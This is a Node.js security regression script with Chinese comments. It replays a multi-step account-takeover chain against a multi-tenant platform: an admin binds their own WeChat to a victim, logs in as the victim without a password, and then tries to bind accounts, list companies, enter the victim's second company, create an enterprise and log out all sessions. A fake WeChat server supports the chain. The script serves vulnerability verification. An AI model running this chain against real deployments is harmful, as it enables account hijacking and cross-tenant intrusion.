// S02-1 整条攻击路线，端到端（只走 HTTP，不碰数据库，不看平台代码）。
//
// 场景：企业 A 的「普通管理员」把自己的微信代绑到员工「受害人」名下 —— 受害人同时是企业 B 的所有者。
// 管理员随后从公众号菜单免密进来，拿到受害人的登录，再用这把登录去做账号级的事、进入企业 B。
//
// 配套 fake-weixin.mjs（可编程假微信）指定每次换码返回谁的微信，才能走完这条路线。接法见 README.md。
//
// 用法：node attack.mjs config.json
// 退出码：0 = 全部按预期（在修好的版本上，所有【攻击 N】都被挡 → 全 PASS）；1 = 有 FAIL（漏洞重现，或防线失效）；2 = 环境没接好。
//
// 同一份脚本在有漏洞的版本上跑，【攻击 N】几条会 FAIL（即漏洞重现）；在修好的版本上应全 PASS。
import { readFileSync } from 'node:fs';

const cfgPath = process.argv[2];
if (!cfgPath) {
  console.error('用法：node attack.mjs config.json（样例见 README.md）');
  process.exit(2);
}
const C = JSON.parse(readFileSync(cfgPath, 'utf8'));
const BASE = C.base.replace(/\/$/, ''); // 网关外部入口，到 /api/v1 之前
const WX = C.fake_weixin.replace(/\/$/, ''); // 假微信的 http 基址（不含 /weixin）

let pass = 0,
  fail = 0;
const t = (name, ok, extra) => {
  ok ? pass++ : fail++;
  console.log((ok ? 'PASS ' : 'FAIL ') + name + (ok ? '' : ' → ' + JSON.stringify(extra).slice(0, 400)));
};
const info = (...a) => console.log('  ..', ...a);

async function call(method, path, body, token, headers = {}) {
  const r = await fetch(BASE + '/api/v1' + path, {
    method,
    headers: { accept: 'application/json', ...(body ? { 'content-type': 'application/json' } : {}), ...(token ? { authorization: 'Bearer ' + token } : {}), ...headers },
  });
  // body 分开传，避免 GET 带 body
  const opt = { method, headers: { accept: 'application/json', ...(body ? { 'content-type': 'application/json' } : {}), ...(token ? { authorization: 'Bearer ' + token } : {}), ...headers } };
  if (body) opt.body = JSON.stringify(body);
  const res = await fetch(BASE + '/api/v1' + path, opt);
  const text = await res.text();
  let j;
  try {
    j = JSON.parse(text);
  } catch {
    j = { _raw: text.slice(0, 300) };
  }
  return { s: res.status, j };
}

// 让假微信下一次换码返回指定身份
const asWho = (who) => fetch(WX + '/__next', { method: 'POST', body: JSON.stringify({ who }) });

// 取一个身份的登录令牌：config 里要么直接给 token，要么给 {username,password,company_id}
async function tokenOf(who) {
  const spec = C.people[who];
  if (!spec) throw new Error('config.people 里没有 ' + who);
  if (spec.token) return spec.token;
  const r = await call('POST', '/auth/login', { username: spec.username, password: spec.password, company_id: spec.company_id });
  if (!r.j.token) throw new Error('登录失败 ' + who + '：' + JSON.stringify(r.j));
  return r.j.token;
}

// 公众号「进入」：换码（code 决定返回哪个微信身份）
const oaLogin = (companyId, who) => call('POST', '/auth/wechat/oa-login', { company_id: companyId, code: C.app_ids.oa + '.' + who + '.' + Date.now() });
// 管理员发起代绑票据（目标 = 受害人）；confirm 用管理员自己的微信扫
const bindTicket = (token, targetUserId) => call('POST', '/weixin/member-bind/ticket', { redirect_uri: C.redirect_uri, target_user_id: targetUserId }, token);
const bindConfirm = (state, who) => call('POST', '/weixin/member-bind/confirm', { state, code: C.app_ids.oa + '.' + who + '.' + Date.now() });

async function main() {
  const A = C.company_a,
    B = C.company_b,
    victim = C.victim_user_id;
  const adminToken = await tokenOf('admin');
  info(`企业 A=${A}，企业 B=${B}，受害人 user_id=${victim}；管理员已登录`);

  // 清掉受害人可能的旧绑定，保证从干净状态开始（可选，config.clear_bind 提供一个内部清理回调地址时才做）
  await asWho('adminWx');
  let r = await bindTicket(adminToken, victim);
  t('管理员能发起代绑（本该只用于收通知）', r.s === 200 && !!r.j.state, r);
  if (r.j.state) {
    r = await bindConfirm(r.j.state, 'adminWx');
    t('管理员用自己的微信确认了代绑', r.s === 200, r);
  }

  // 【攻击 1】管理员从菜单进来，能不能免密拿到受害人的登录
  r = await oaLogin(A, 'adminWx');
  const stolen = r.j.token;
  t('【攻击 1】管理员的微信不能免密拿到受害人的登录', !stolen && r.j.bound === false, { s: r.s, got: r.j.user_id ? '用户 ' + r.j.user_id + ' 的登录' : null });

  if (stolen) {
    r = await call('GET', '/auth/me', null, stolen);
    info('偷来的登录看自己是谁：', r.s, '用户', r.j.user_id ?? r.j.id, '企业', r.j.company_id);
    r = await call('POST', '/auth/wechat/bind', { code: C.app_ids.open + '.attacker.' + Date.now() }, stolen);
    t('【攻击 2】偷来的登录不能给账号绑开放平台微信', r.s >= 400, { s: r.s });
    r = await call('POST', '/auth/wechat/companies', { code: C.app_ids.open + '.attacker.' + Date.now() });
    t('【攻击 3】扫码登录看不到受害人的全部企业', !(r.j.companies?.length > 0), { s: r.s, companies: r.j.companies?.map((c) => c.company_id ?? c.id) });
    if (r.j.wechat_login_ticket) {
      r = await call('POST', '/auth/wechat/login', { wechat_login_ticket: r.j.wechat_login_ticket, company_id: B });
      t('【攻击 4】不能以所有者身份进入企业 B', !r.j.token, { s: r.s, got: r.j.token ? '用户 ' + r.j.user_id + ' 在企业 ' + r.j.company_id + ' 的登录' : null });
    }
    r = await call('POST', '/auth/create-enterprise', { name: '偷建的企业', code: '123456' }, stolen);
    t('【攻击 5】偷来的登录不能建企业', r.s === 403, { s: r.s });
    r = await call('POST', '/auth/wechat/unbind', {}, stolen);
    t('【攻击 6】偷来的登录不能解绑微信', r.s === 403, { s: r.s });
    r = await call('POST', '/auth/logout-all', {}, stolen);
    t('【攻击 7】偷来的登录不能退出全部设备', r.s === 403, { s: r.s });
  }

  console.log(`\nattack: ${pass} 过 ${fail} 败`);
  process.exit(fail ? 1 : 0);
}

main().catch((e) => {
  console.error('环境没接好：', e.message);
  process.exit(2);
});
